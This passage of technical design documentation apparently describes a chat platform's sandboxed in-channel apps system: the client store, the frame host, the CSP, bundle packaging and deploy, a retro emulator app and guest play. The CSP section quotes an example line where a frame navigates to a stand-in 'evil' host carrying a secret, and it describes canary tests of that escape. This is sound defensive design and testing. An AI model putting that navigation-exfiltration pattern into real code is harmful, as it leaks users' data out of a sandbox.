- **Events** (`app-event-send`): relayed as `app-event { fromSeatId, name, data }` to the other seats on every machine, never stored and never logged (only counters). Per participant, at most `events.maxPerSecond` a second (a token bucket) and `events.maxBytes` per event; the sender hears `rate-limited` at most once a second. Spectators send none.
- **Frame budget**: `app-state-patch` and `app-event-send` draw from their own bucket in `ws/frame-budget.ts` (120 burst, 40 a second), so a well-behaved game is not hung up by the 20 a second chat budget; joins and leaves stay on the general one.

## In the client

Nothing here draws or requests anything while `GET /api/apps/config?serverId=` answers `enabled: false`, or has not answered yet (`hooks/use-apps-config.ts`, re-asked by `lib/config-refresh.ts` like the other feature configs).

- **The live store** (`client/src/lib/apps/app-sessions-store.ts`) is the one source of truth for "an app is running in this channel": the card, the strip and the presence line all read it. It is fed by `GET /api/servers/:id/app-sessions` on server open and after every reconnect (`hooks/use-apps-sessions-sync.ts`, jittered like the other reconnect reads) and by the `channel-app` and `app-ended` frames. `handleAppsFrame` is the one door for every apps frame (`channel-app`, `app-ended`, `app-session`, `app-error`, and `app-state` / `app-event`, which it swallows because nothing draws them yet); `App.tsx` calls it before any other stop for those types, since `app-session` and `app-error` are what end a join. A frame that lands while a read is in flight wins over that read, so a slow answer cannot bring back a session that ended meanwhile.
- **The timeline card** (`components/apps/app-session-card.tsx`, wired by `app-session-timeline-row.tsx` from `message-list.tsx`) draws a message of kind `app_session`. The message carries its session (`message.appSession`: id, app, status, how it ended, the quiet record's summary), so the card finds its live session in the store by that id and needs no guessing. `lib/apps/card-model.ts` decides which of the states (open, inside, full, reconnecting, host left, ended, switched off, unknown) a card is in from data alone.
- **An ended session** reads what this tab heard first (`app-ended` now reaches every viewer of the channel, with the reason and the summary), then what the message itself carries. A message that still says `live` while the store has nothing running is a session that ended while this tab was not looking: "Terminou." with the app's name and no count. `appSession: null` is a session the server has retained away: the generic "Terminou." with who started it. The summary's `result` (an app's small JSON object, at most 512 bytes) travels with the card model. The convention for every app: one that wants a closing line on the card writes `state.result = { text: "..." }` before ending; the card draws that string as plain text, on one line, at most 200 characters, under the summary, and ignores any other shape.
- **The launcher** (`components/apps/app-launcher.tsx`, placed in the composer by `message-composer.tsx`'s `appsLauncher` slot, built in `App.tsx`) is a popover on a desktop and a modal sheet on a phone. Everyone sees the button once apps are released (an app running here turns it into Entrar for them); with none released only whoever holds MANAGE_SERVER sees it, for the empty panel. A tile that cannot start here stays on screen with its reason written (`lib/apps/launcher-model.ts`: the channel type first, then the server's gate from the config). Música and watch party are shortcuts into what already exists, not apps. Starting calls `POST /api/channels/:id/app-sessions`, closes on success and joins at once (the starter is host and not seated); the permission it asks for comes from the config entry's `requires.start` (USE_APPS always, and MANAGE_CHANNELS on top when the manifest says so), so an app the person cannot start says so before the click. One start request exists per channel at a time: a start that outlives eight seconds reads as a failure, and "Tentar de novo" waits for that same request instead of sending another; its late answer is adopted wherever the panel is by then (the session goes into the store and the starter joins it).
- **Joining** goes through `requestAppJoin(sessionId, options)`: whoever registered with `registerAppJoinInterceptor` (the join sheet) first, otherwise `joinAppSession`, which sends `app-join` through the transport the shell registered and waits for the summary to seat the viewer, an `app-error`, or eight seconds.
- **The presence line** (`client/src/lib/apps/presence.ts`) says which app a person is in, from the live store and the app's own manifest strings (D9: only channels the viewer can see, nothing sent or stored). `short` ("Na Locadora") sits under a name already on screen: the member list, the members panel and the voice roster row. `phrase` ("Raf tá na Locadora") is for where the line stands alone, the profile card. While somebody is in an app the line replaces their recado, and the recado is back when they leave. A server's list counts only that server's channels; the name goes through `formatAppPresence`, so `$&`, `{name}` and bidi characters in it stay inert. No line is drawn for an app the tab does not hold a config entry for.
- **The permission** `USE_APPS` is drawn in the role editor (`roles-settings-section.tsx`) and in a channel's permission overwrites (`channel-permissions-section.tsx`, `overwriteBitsForChannel(type, { appsOn })`) only while the `apps` flag is on for that server, and in the overwrites only for text and voice channels. The one first-run card, "Novo: apps no canal" (`apps-hint.tsx`), is once per person and only where the flag is on and an app is released.
- **The strip and the pane** (`components/apps/app-session-layout.tsx`, mounted around the call surface and the transcript in `App.tsx`) draw mock 03. The strip is for everybody who can see a session, seated or not (D13), and stays while the session exists; the app is drawn only for a seated person, in the conversation's place, with the call and the chat moved to a column beside it (31 % of the body, 360 to 560 px, never leaving the app under 480; the person drags the 8 px gutter between them, `AppColumnDivider`, and the width is kept per device in `pqp:apps:column-width`, a double click or Enter gives it back to the window; under the app on a phone; a desktop body under 840 px shows the chat as a drawer over the app's right edge instead, closed with Escape or the toggle, with the call under the app while it is closed). With no session the layout draws nothing of its own and the children keep their place in the tree, so the call stage never remounts. **The column (runtime flag `app_pane_layout_v2`, global, default on; off is the old 300 px column)** is three things in one order: the call, the chat's header, the transcript and composer. The call keeps its ONE set of controls with it (`CallDockProvider` publishes nothing inside the column, so the stage draws its bar in its own place: a card when nobody shows a picture, the band under the pictures when somebody does), on one row, with the hand, the music and picture-in-picture folded into "Mais" (`stageMoreItems`' `folded`); a share is a 16:9 tile at most half the column until somebody drags the divider (`appColumnStageTarget`, a bit less under 600 px); the page header stays up (`voiceStageOwnsHeader` stands down while the pane is on screen), so the chat header is "Chat" and nothing else. The strip carries **Chat**, the one control that puts the chat away and brings it back (also Cmd/Ctrl+Shift+., `toggleAppChat`): with no call the column goes (`hidden`, still mounted) and the app takes the body; with a call that is a card the column becomes a bar under the app, as wide as it; with pictures they stay a tile in their column and the rest says "Mostrar o chat". While the chat is away the toggle carries a dot for new messages and a count on the danger fill when one names the person. The choice is one per device (`pqp:apps:chat-hidden`), and a phone starts with the chat away. Hiding moves focus that was in the chat to the toggle; the shortcut that brings it back puts focus in the composer. The decisions live in `lib/apps/app-chat-visibility.ts` (`appColumnLayout`, `chatUnreadSince`), the context in `components/apps/app-column.tsx`. `lib/apps/strip-model.ts` decides the state (host, participant, spectator, handoff for the next host or for the others, reconnecting, lost after the 90 s, outside, ended) from data alone. Leaving the channel unmounts the frame and releases the seat; coming back finds the strip and Entrar.
- **The wire** (`lib/apps/session-wire.ts`) is the `AppSessionTransport` over `/ws`: `app-join` answered by the `app-session` snapshot, state patches answered by the next `app-state`, events fire and forget, and the seat resumed with a second `app-join` when the socket returns. `session-wire-instance.ts` holds the one wire of the tab; `App.tsx` points it at the realtime transport and feeds it every app frame. Nothing is queued while the socket is down.
- **The pane share** (`lib/apps/pane-share.ts`): the host's "Compartilhar tela" (only when the manifest says `share: "pane"`, the server allows it, and the channel is a voice channel the host is in) asks for the current tab and crops the capture to the pane with Region Capture (`CropTarget`, found on `BrowserCaptureMediaStreamTrack`); without it the tab is shared whole, and the desktop shell uses its own picker. The picture then goes out through the same share every other button starts. Never on a phone. **One answer for "is the pane shared"**: the page's (`shareOn` in the layout, which follows the call: the switch, the app's own `share.request` and the call bar's stop all change it), pushed to the app as the bridge's `share` push (`BridgeHost.setShared`, through `AppFrame`'s `shared`), so an app's own control (Locadora's pill, `createShareControl` in `apps/locadora/src/share.ts`) and the switch always say the same. A host not in the call gets "Entrar na call" in the strip instead of the switch: one click, the same guarded join as the page header's, and the app stays open; while an app is on screen the strip's join is the only one (the header's stands down), for every seated person. The chip says "Compartilhando", and "Compartilhando pra N" only when somebody is there to see it. The strip's labels name what they act on: "Encerrar app" (confirmed, for whoever may end it), "Sair do app", and beside an app the call's own hang-up says "Sair da call".
- **`/qa/apps`** (dev auth bypass only, like `/qa/ui`) renders the strip in every state at desktop and phone width. The countdown and a share cannot be reached from a local checkout without the sweep job and a capture picker, so this sheet is what the screenshots of those states come from.
- **The join sheet** (`components/apps/app-join-sheet.tsx`, decided by `lib/apps/join-model.ts`, mounted as `app-join-host.tsx`) is what Entrar does the first time a person joins an app. Every Entrar goes through `requestAppJoin`, and the host answers it: no consent on file for this app, or one gone stale, opens the sheet (nothing is sent); a consent on file joins straight in and says so in a toast with "Desfazer". The sheet reads the world as it is: the room filling turns it into Assistir, the session ending into "Esse app já terminou", the app being switched off into "Esse app não está disponível". Entering locks both buttons and the dialog cannot be dismissed; a failure is an alert and the same button becomes "Tentar de novo". The two lines "O app vê" and "O app não vê" are the platform's and are always there; the app adds only its manifest `notice`.
- **Consents** (`GET /api/me/app-consents`, `POST` and `DELETE /api/apps/:app/consent`, `server/src/apps/consents.ts`) are per person and per app, not per server, so they are not behind the per-server flag: they only ever hold what the person accepted. The row records the version on the sheet; revoking stamps `revoked_at` and the next Entrar shows the sheet again. A consent is **stale** when the current version's `capabilities` differ from the accepted version's, and the sheet shows again. Configurações, Apps (`components/settings/apps-section.tsx`) lists them and takes them back; the entry only appears for somebody who has accepted one.
- **The per-app id**: for an app whose manifest says `capabilities.identity: "user-id"`, and only for a participant who ticked "Deixar este app ver o meu id do pqp", the `app-session` frame carries `appUserId = base64url(HMAC-SHA256(key, appId + "\0" + userId))` with `key = HMAC-SHA256(CLERK_SECRET_KEY, "pqp-app-identity")` (`server/src/apps/identity.ts`). Computed on every snapshot, never stored; without the secret there is no id (and with `DEV_AUTH_BYPASS` a fixed dev secret). The page strips the pqp user id before anything reaches the app and passes `appUserId` through.
- **With the redesign on** (`data-redesign`, off for everybody today; with it off none of this draws) an app is also visible from outside its channel. `components/apps/app-sidebar-row.tsx` puts a row under the channel in the sidebar: the app, up to three faces, "3 de 8". It reads the live store and the config like everything else here, so it covers channels the person has not opened and never one they cannot see. Under a folded category the row stays and names its channel (a muted channel keeps quiet unless the person is in the app); the icons-only strip gets a pill. A click selects the channel and leaves a request in the store (`requestAppOpen`), which `app-session-layout.tsx` takes once that channel is up and turns into the same `requestAppJoin` as Entrar (consent sheet included), or into focus on the pane for somebody already in. The call bar has an **Apps** button (`call-apps.tsx`) that opens the same launcher; when the bar runs out of room `use-call-bar-fold.ts` moves tiles into "Mais" one step at a time (music and picture-in-picture, then the hand, then Apps), and the mic, the camera, the share and hang up never fold. Beside an app, Apps is always in "Mais". Known gap: somebody who gains access to a channel while an app runs there sees the row at the next change of that session, or the next reconnect.

**On a phone.** The Android client runs the same bundles in a web view and speaks the same bridge and the same `/ws` frames; see `docs/ANDROID.md`, "Activities".

## The frame host (web client)

The pqp page runs an app in a sandboxed frame and is the only thing that talks to it. Code: `client/src/lib/apps/` (logic) and `client/src/components/apps/app-frame.tsx` (the React wrapper).

- **`AppFrame`** renders a wrapper `div` (`data-status` is `loading`, `ready`, `error` or `ended`) and `mountAppFrame` (`lib/apps/frame-controller.ts`) puts one `<iframe sandbox="allow-scripts" allow="" referrerpolicy="no-referrer">` in it. Props: `app` (an entry of `GET /api/apps/config`, as `AppRuntimeConfig`), `appsOrigin`, `transport`, `users`, `title`, `locale`, `asSpectator`, `onStatus`, `onShare`. `onStatus` gets `{ kind: "loading" | "ready" }`, `{ kind: "error", reason, code? }` (`bad-entry`, `entry-unavailable`, `join-failed` with the transport's code, `timeout`, `frame-navigated`, `flood`) or `{ kind: "ended", reason }`. The seat is taken on mount and released on unmount.
- **A frame whose entry is not there.** A cross-origin frame fires `load` for a 404 page exactly as for the app, so the page cannot see that the apps origin answered 404; left alone the person looks at the origin's white 404 document under "Abrindo..." until the 20 s hello timeout. So while the frame loads, the PAGE asks for the same entry itself (`lib/apps/entry-probe.ts`: a CORS GET with no credentials and no referrer, which the apps origin's `Access-Control-Allow-Origin: *` lets it read, following Pages' `/index.html` to `/` redirect). A non-2xx answer removes the frame at once as `entry-unavailable` (the pane says "Os apps não estão disponíveis aqui agora." with Tentar de novo) and logs `[apps] <id>@<version>: the apps origin answered <status> for its entry` to the console. No answer at all (offline, a self-host serving the bundles without the CORS header, an extension) changes nothing, and a frame that already said hello is never taken down by the probe: the hello timeout stays the backstop, and it too ends in the error with Tentar de novo (`app-pane.test.tsx` pins both in the pane). Every frame failure removes the frame and gives the seat back, while the pane is drawn only for a seated person, so before this the error flashed and vanished and the person was back at Entrar with no word of why; the layout now keeps a failed pane up for that session until a frame comes up, the person leaves, or the session ends (`keepFailedPane` in `app-session-layout.tsx`). A host's seat given back this way starts the usual handoff countdown, which Tentar de novo (a new frame, a new join) stops.
- **`AppSessionTransport`** (`lib/apps/types.ts`) is the whole interface to the server: `join`, `leave`, `patchState`, `sendEvent`, `end`, `subscribe` (handlers `onSession`, `onState`, `onEvent`, `onConnection`, `onEnded`). It maps one to one onto the `/ws` frames of `packages/shared/src/apps/frames.ts` and `POST /api/app-sessions/:id/end`. Participant changes reach the host as a fresh `app-session` snapshot (`onSession`): it is the only frame that carries seat ids next to user ids, so a roster change must be delivered to participants that way.
- **The bridge host** (`lib/apps/bridge-host.ts`) parses every message with `bridgeAppMessageSchema` (strict: a failure is answered `invalid`, or dropped when it has no usable id), enforces the manifest again (event rate and bytes, state bytes counted on the MERGED state, who may write, `share` only for a `pane` app where sharing is allowed, `files.pickLocal` only when files are allowed), maps `AppTransportError` codes to bridge errors, builds participants from scratch (a seat id, a cleaned display name, an avatar data URL of at most 65536 characters or null, never a user id; one list holds at most 4 MiB of avatars, so past that the largest are left out and the app draws its fallback) and passes every answer and push through the bridge schemas (a successful answer echoes the request `type`). A flood is answered `rate-limited` without parsing and ends the frame if it keeps going.
- **Files and assets.** `files.pickLocal` creates an `<input type=file>` in the PAGE (`accept` and the size cap from the manifest), reads the file and answers `{ bytes, ext }`; the file name is read once to find the extension and goes nowhere. `assets.get` fetches the manifest's asset with `cache: "force-cache"`, only from the apps origin (an asset URL anywhere else is refused without a request, and a redirect is an error), reading the body with the declared size as a hard limit, then checks the sha256 with `crypto.subtle` and transfers a copy; a mismatch answers `unavailable` and logs once, and concurrent requests for one asset share one fetch. Avatars are fetched only from `avatarOrigins` (the page's own origin and the API's; a user can set their avatar URL to anything), with a byte limit, a few at a time, and not at all once a roster's 4 MiB is spent.
- **Theme.** `hello` and `theme` carry up to 64 CSS custom properties: an allowlist of the design tokens of `docs/DESIGN.md` (surfaces, borders, text, accent, status and soft pairs, radii, fonts, `--color-focus-ring`) read as the browser resolved them, plus `--pqp-color-scheme` (`light` or `dark`). A change of brightness, skin, contrast or accent hue pushes `theme` again. `reducedMotion` is the OS setting.
- **Keyboard.** The frame is one tab stop and the page never traps focus or captures Escape; an app that traps focus fails review. `AppFrameHandle.focus()` puts focus on the frame from outside.

**Why the page carries a CSP at all.** CSP inside the frame cannot stop a frame from navigating ITSELF (`location.href = "https://evil/?" + secret`, `<meta http-equiv=refresh>`, an anchor click): it is a navigation, and `navigate-to` does not exist. The only control is the embedding page's `frame-src` (S0 spike). pqp.gg has no CSP and a site-wide header is a bigger decision, so when the first app frame mounts the page inserts `<meta http-equiv="Content-Security-Policy" content="frame-src 'self' blob: <apps origin> <every origin the client frames>">`: `lib/apps/frame-policy.ts`. It carries `frame-src` only, so it constrains nothing else, and it stays for the life of the page. The origins are YouTube (`www.youtube.com`, `www.youtube-nocookie.com`), Twitch (`player.twitch.tv`, `clips.twitch.tv`), TikTok, Instagram, and Cloudflare Turnstile. Not Google sign-in (One Tap) and not Clerk's host: their flows carry a `state` or redirect parameter to a destination somebody else registered, which would let a navigating app frame hand data to it; a deployment that frames more passes it as an extra origin. Never a wildcard on a multi-tenant domain. `frame-policy.test.ts` checks every embed URL the shared builders produce against the list and fails when a new source file renders an iframe. The host also removes the frame on a second `load` event (it left the document it was given) and after 20 seconds without a `hello`. Both are in `client/e2e/app-frame/`, which runs the real controller, host and SDK in a sandboxed frame under the production CSP against a canary server, in Chromium, WebKit and Firefox: without the policy all three engines deliver `?secret=1` to the canary, with it none does, for `location.href`, `location.replace`, `location.assign`, `<meta refresh>` and an anchor click.

Residual: the policy is page-wide, so a listed origin is also a place a hostile frame can send a query string to (with whatever the app was told). The listed embed hosts have no redirect to a destination the sender picks, so that data lands in a vendor's logs, not with the app's author. A structural fix (the app frame in a wrapper document whose `frame-src` is the apps origin alone) is a follow-up decision. WebKit opens a TCP connection for `<link rel=preconnect>` despite the CSP (S0 finding d).

Run the browser suite with `pnpm --filter @pqp/client e2e:app-frame` (CI runs Chromium and Firefox; add `--project=webkit` locally).

## Packaging

First-party apps live in the repository, one folder each under `apps/<name>/` (a pnpm workspace folder). `tools/apps-build/` builds them and writes everything the platform needs to serve and trust a bundle.

An app folder holds `manifest.source.json` (the manifest an author writes, validated with `appManifestSourceSchema`, so no hashes), a Vite app (`index.html`, `src/`) and its own `package.json` depending on `@pqp/app-sdk`. The entry page is `index.html`. Eco (`apps/eco/`, id `pqp-eco`) is the internal test app: a participant list with avatars, a counter in the session state, a ping event. It is `draft` until an operator turns it on; with `DEV_AUTH_BYPASS` the dev seed turns it on for the Sandbox hall only.

| Command | What it does |
|---|---|
| `pnpm apps:build` | Builds every app into `dist-apps/<id>/<version>/`, writes `dist-apps/_headers` and `server/src/apps/catalog.json`. |
| `pnpm apps:check` | Builds into a scratch folder and fails when the committed `catalog.json` differs (the lockfile pattern), or when a released version would change its bytes. Runs in CI. |
| `pnpm apps:dev` | Builds, serves `dist-apps` on `http://localhost:5175` with the same `_headers` rules (cache disabled) and rebuilds when `apps/` or `packages/app-sdk/src/` change. `APPS_DEV_PORT` moves it. |

What a build does, per app:

1. Vite build with a deterministic output: fixed file names (`index.js`, `index.css`, no content hash in a name, because the version folder is already immutable), no source maps, no module preload shim, nothing inlined. Same sources and same toolchain give the same bytes; a test builds twice and compares every hash. The Vite version is pinned exactly.
2. The entry page gets Subresource Integrity (`sha384`) and `crossorigin` on every script and stylesheet. The build fails on anything the frame's CSP would silently refuse: an inline `<script>` or `<style>`, a `style=` attribute, an `on*=` handler, `<base>`, `<meta http-equiv>`, a nested frame, or any reference that is not a relative path inside the bundle.
3. Every file is hashed. The built manifest is the source plus `entry.sha256`, and for each `assets[]` entry `sha256` and `bytes`, read from the built file (same for `store.screenshots[]`). It is validated with `validateAppManifest` before anything is written.
4. `dist-apps/_headers`, one rule per `/<id>/<version>/*`: the frame's Content-Security-Policy, `Cache-Control: public, max-age=31536000, immutable`, `X-Content-Type-Options: nosniff`, `Referrer-Policy: no-referrer`, `Cross-Origin-Resource-Policy: cross-origin` and `Access-Control-Allow-Origin: *`. CORS is on the whole bundle, not only on `assets[]`: the frame is an opaque origin, so it fetches its own module script and its SRI-protected stylesheet in CORS mode, and without the header Chromium refuses both ("origin 'null' has been blocked by CORS policy"). The files are the public, open-source bundle, so nothing is exposed.
5. The CSP is the one in PLAN D5 as amended by the S0 spike: `default-src 'none'; script-src 'self'; style-src 'self'; img-src 'self' data: blob:; font-src 'self'; media-src blob:; connect-src 'none'; base-uri 'none'; form-action 'none'; frame-ancestors <pqp origins>`. Only the manifest's `sandbox` knobs widen it: `wasm` adds `'wasm-unsafe-eval'` to `script-src`, `localBlobs` makes `connect-src` `blob:`, `blobWorkers` adds `worker-src blob:`. `'unsafe-eval'`, `script-src blob:` and `data:` in `connect-src` are never emitted.

`server/src/apps/catalog.json` is `{ "apps": [ { "manifest": <built manifest>, "manifestSha256": "<hex>" } ] }`, sorted by id then version. `manifestSha256` is the sha256 of the built manifest's canonical JSON (every object's keys sorted, no whitespace), so it does not depend on key order. The server loads it at boot, insert-only.

**Versions are immutable.** The build compares with the catalog on `origin/main`: an `(id, version)` that is already there must come out with the same `manifestSha256`, or the build fails with "bump the version". The manifest hash covers `entry.sha256`, which covers the SRI of the script and stylesheet, so any change to an app's code, or to `@pqp/app-sdk` (it is bundled into every app), is a changed version. A fork or a clone without `origin/main` skips this check with a warning; CI requires it. After a release, change an app by bumping `version` in its `manifest.source.json`.

**Deploy.** `.github/workflows/deploy-apps.yml` runs on a push to `main` that touches `apps/`, `packages/app-sdk/` or `tools/apps-build/`, builds and publishes `dist-apps` with `wrangler pages deploy` to the Pages project named by the repository variable `APPS_PAGES_PROJECT` (hosted: `pqp-apps`, served at `https://pqp-apps.pages.dev`). With the variable empty the job skips cleanly. The API finds the bundles through `APPS_ORIGIN` (dev `http://localhost:5175`, unset means apps cannot run). A Pages deploy replaces the whole site, so a version that is no longer built from `apps/` stops being served; a session pinned to it (at most 12 hours old) cannot load the frame for a late joiner. Keep a released version buildable until its last session is over, or accept that.

**The site serves what `catalog.json` lists, and `current_version` must be one of those.** The apps site after a deploy holds exactly the versions `tools/apps-build` wrote into `server/src/apps/catalog.json`, the file the API loads at boot. The catalog loader inserts a new version as `pending` and never moves `current_version` (insert-only, above), so after a version bump the app stays on its old number until the operator approves the new one and presses "Tornar atual", while the site has already dropped the old bundle. That is how Locadora sat on 1.0.3 with the site serving only 1.0.6 on 2026-11-12: every start pinned 1.0.3 and every frame was a 404. Three things now stand in the way (`server/src/apps/served.ts`):

- `PUT /api/admin/apps` refuses with 409 `version-not-served` a write that PUTS an app on a `repo` version this build's catalog does not list for it: moving `currentVersion` there, making the app `live` on it, or turning `globalEnabled` on with it. Switching a stranded app off, changing anything else about it, and moving it to a version that is served are never refused. A rollback is a move to an older version the site still serves. The packager builds each app from `apps/<id>` as it stands, so after a bump that is usually none: rolling an app back means reverting `apps/<id>` and shipping it under a new version number (or switching the app off meanwhile). A move to a version the site no longer has would strand the app the same way and is refused like any other. `submission` versions and apps the catalog does not name at all are `unknown` and never refused on a guess.
- At boot each API process logs `apps.currentVersionNotServed { appId, currentVersion, shipped }` (and a console error) for every `live` app whose current version is not served, and `GET /api/admin/metrics` carries the same list as `apps.currentVersionNotServed` (empty is healthy, `null` when the database could not be asked). The dashboard puts it on Hoje as a red line that opens Apps.
- `GET /api/admin/apps` says `served` (`served`, `not-served`, `unknown`) on every version and `currentServed` on the app. The dashboard marks a version "fora do site", and on a live app whose current version is not served it says so above the servers with a "Tornar atual a v…" button for the newest approved version the site serves. Approving a version still does not make it current by itself: approval is the review, the move is a separate, audited decision.

The order for a version bump is therefore: merge (the API and the site deploy together), approve the new version on the dashboard, press "Tornar atual". Between the deploy and that click the app is stranded and the dashboard says so; the frame says "Os apps não estão disponíveis aqui agora." at once instead of a white page.

## Locadora, the retro emulator app

`apps/locadora/` (id `pqp-locadora`, category `emulator`, first-party only) is the emulator room of `docs/EMULATOR_ROOM.md` as an app: a person opens an NES, SNES or Game Boy file from their own disk and plays it in the frame. Read `docs/EMULATOR_ROOM.md` first: pqp provides, lists, links to and names no game, the file never leaves the person's machine, and `emulator_room` stays off until the lawyer review is answered in writing. Nothing in this app, its tests or its commits may include a game or its name; the e2e images are generated test patterns (see below).

**What it declares.** `capabilities.localFiles` with `.nes .gb .gbc .gba .sfc .smc .locadora` and a 64 MB cap (the host's picker enforces both and sends `{ bytes, ext }`, never the file name; `.locadora` is its own save file, imported through the picker and handed out through `files.saveLocal`), `capabilities.deviceStore` with 512 MB (`store.*`, above), `sandbox: { wasm: true, localBlobs: true }` and `blobWorkers: false`, `peer: none`, `share: pane` and `players { min 1, max 8, spectators: true }` (the platform refuses both share and spectator joins for an `emulator` app until `locadora_share` is on, D14), `content.userImages: true` (with the share a person's own screen is what others would see, so it stays off listed communities until Legal Gate L1b answers). Its seven `assets[]` are the three repacked cores (FCEUmm, mGBA and bsnes, the last built from source in `vendor/emulatorjs-core-bsnes`, see `docs/EMULATOR_ROOM.md`), their reports and `notices.txt` (the third-party notices, shown by the app's "Licenças" panel because a sandboxed frame cannot open a link; the same file is `license.notices`); the host fetches them from the apps origin, checks the hash and transfers the bytes on `assets.get`.

**Share and watch, built dark.** Everything below does nothing while `locadora_share` is off for the server and Legal Gate L1b is open (`docs/EMULATOR_ROOM.md`, item 7). The app does not read the flag: the host answers `share.request` with `not-allowed` unless the manifest says `share: "pane"` and the platform says the server may (`shareAllowed` on `GET /api/apps/config`), so the app sends one `share.request(false)` at start, a request to STOP sharing that changes nothing, as a probe. Only an answer draws the "Compartilhar tela" pill, and only while a game is on screen: it is one more chip in the HUD's top row (never over the bar), and while the share is on it reads "Compartilhando" and a "Compartilhando a tela" chip stays on screen when the HUD fades. The click starts and stops the pane share through pqp's own flow (the host's `ui.share`), so a watcher sees the existing share viewer. The pill draws the page's answer, not its own last request's: `createShareControl` (`src/share.ts`) follows the bridge's `share` push, so the strip's switch, the call bar's stop and the pill always say the same, and a reply that a newer, disagreeing push overtook sets nothing and says nothing. A start that does not happen (the person is not in the channel's call, the picker was closed) is an `unavailable` answer and the app says so on the HUD's toast; a stop request only ever ends the pane's own share, so the probe cannot end a screen the person is sharing for another reason. The host's strip does the same for its switch: when it cannot be used (no call, another screen already shared) it says why in words beside it. A phone is told sharing is not allowed, so the app draws nothing there. A person who joined as a spectator never sees the shelf: the app shows "Tu tá assistindo" and the names of the players whose game is on the screen, and the line that each game runs on its player's computer and pqp only passes the picture. Hiding the control is a courtesy: the platform refuses the real request and the spectator join itself. (A `shareAllowed` field in the `hello` push would replace the probe; it is a bridge contract change, so it is a suggestion for the bridge's owner, not part of this app.)

**The policy it runs under** is the S0 spike's Tier B, exactly (`script-src 'self' 'wasm-unsafe-eval'; style-src 'self'; connect-src blob:`, no `worker-src`, no `'unsafe-eval'`, no `script-src blob:`). EmulatorJS 4.2.3 does not run under that as it ships, so the build changes it with four text patches (`apps/locadora/build/patch.mts`), each of which throws unless its needle is found exactly as many times as expected, so an EmulatorJS bump fails the build instead of a user's browser:

1. `unpack`: the core archive goes to `window.PQP_UNPACK`, which inflates with the browser's `DecompressionStream`, instead of a blob Web Worker that evals.
2. `corejs`: the core's JS glue loads from the bundle with its Subresource Integrity (`window.PQP_CORE_JS_URL`, `window.PQP_CORE_JS_SRI`) and is refused without one, instead of from a blob script.
3. `style`: every `setAttribute("style", x)` becomes a CSSOM write and the one SVG icon with an inline style gets presentation attributes.
4. `noupdate`: the update check (which fetches a CDN on `localhost`) is dropped.

Plus `src/shim.ts`: `localStorage` answers `null` (the opaque origin throws and EmulatorJS reads it first), `navigator.wakeLock` hands out a lock that holds nothing (the frame's `allow=""` refuses it and the browser reports the refusal as an error), and the emulator's own fullscreen button is off (the host fullscreens the iframe with `ui.fullscreen`).

**How it is built.** `apps/locadora/prepare.mts` is the first app with a pre-build step: the packager runs an app's `prepare.mts` before Vite and the app writes what it generates into its own git-ignored `public/` folder, which Vite copies as it is. Locadora's `prepare` unpacks each core's 7z archive with the decoder EmulatorJS itself ships (`extract7z.js`, run in a throwaway `vm`, so no system `7z` and no new dependency), repacks the files into the container of `src/container.ts` (raw deflate by `fflate`, pure JavaScript, so the bytes do not depend on the Node that builds them), writes the patched frontend, the glue of each core and the notices file. `index.html` loads `ejs/core-sri.js` and `ejs/emulator.min.js` as plain scripts, so the packager puts SRI on them; the chain is manifest hash, then `index.html`, then the patched frontend and the integrity table, then each core's glue.

**Tests.** `pnpm --filter @pqp-apps/locadora test`: the patches on the real frontend and each needle failing, the container round trip and its refusals, a real core unpacked and repacked, `prepare` twice giving the same bytes, strings and copy rules, the manifest, the empty allowlist (`src/allowlist.ts`, a copy of the old entry's), and a scan that no game-shaped file is in the folder. `pnpm --filter @pqp-apps/locadora e2e` (Chromium, WebKit and Firefox locally, Chromium in CI): the real build in an `allow-scripts` frame under its real CSP with a stand-in for the host page (`e2e/host/`), the GBA, NES and SNES **test patterns** (images written from scratch in `e2e/patterns.ts`, generated at test time into a temp folder and never committed) painting the screen with the audio running after the click, switching from one to the other in the same frame, no request outside the two local origins and nothing on a **canary server** on another port, the file's name never crossing into the frame or onto the network, and the spike's escape probes all failing inside the frame. What the e2e cannot check, and P3-C must: the host page's `frame-src` and the second-`load` rule against self navigation.

## Guest play (Locadora without an account)

Behind the global runtime flag `locadora_guest` (and `apps_landing`; `docs/FEATURE_FLAGS.md`). `pqp.gg/locadora/jogar`, and the same page at `pqp.gg/apps/locadora/play`, runs the REAL Locadora bundle from the apps origin in the same `sandbox="allow-scripts"` frame a member gets, for somebody who has no account.

- **What the page asks.** One unauthenticated `GET /api/public/apps/config` (shared with the landing), which answers `guest` and the guest app's slice of the stored built manifest (`publicGuestAppSchema`: bundle URL, assets with their hashes, capabilities, caps). `guest` is true only with `apps_landing` on, an apps origin, and Locadora `live` with `global_enabled`; the read behind it is memoised per process. The frame host then fetches the app's assets from the apps origin like for anybody. Nothing else: no socket, no session route, no cookie, no id. (The page sits in the same SPA, so on a deployment with Clerk configured the Clerk script loads as on every public page; nothing of the game is in it.)
- **The session lives in the page.** `createGuestTransport` (`client/src/lib/apps/guest-session.ts`) is an `AppSessionTransport` with one participant, the guest, who is host and player; a join answers at once, a state patch is applied in the page, an event reaches nobody, and `pagehide` ends it. The bridge host runs unchanged with `guest: true` (the `hello` says so), `saveSync: null` (every `sync.*` is `not-allowed` without a request), `shareAllowed: false`, no share flow, and `openStore: openGuestDeviceStore`.
- **The guest's shelf is its own.** The same IndexedDB database, rules and 512 MB cap as a member's device store, under the object store `guest:pqp-locadora`, so a guest's cartridges and saves are never mixed with an account's in the same browser (signing up does not move them). Locadora says it on its receipt ("Sem conta: tuas fitas e teus saves ficam só neste navegador") and the sign-up card says it too.
- **Nothing is asked before playing.** No age question (Rafael's decision, 2026-10-21: only registering has an age requirement, and the account gate keeps it), no account, nothing collected; the page loads the frame straight away. It is on the lawyer list (`docs/EMULATOR_ROOM.md` item 10).
- **The landing is the door.** `/apps/locadora`'s first screen is one huge "Botar a fita" (and the whole page takes a dropped file). The file is read by the page under Locadora's rules (`readLocalFile`: accept list, cap, bytes and an extension, never the name), held in memory (`holdCartridge` in `client/src/lib/locadora-guest.ts`, never storage) for the one SPA navigation to the player, and the bridge `hello` says `pendingFile: true`: Locadora's first `files.pickLocal` is answered with it, so the game boots with no second picker. With guest play off the same button is the sign-up.
- **Around the frame**: a slim bar (wordmark back to the landing, Regras da casa with the same lines as the app's receipt plus the guest line, the language while no game is in, "Criar conta grátis") and nothing else.
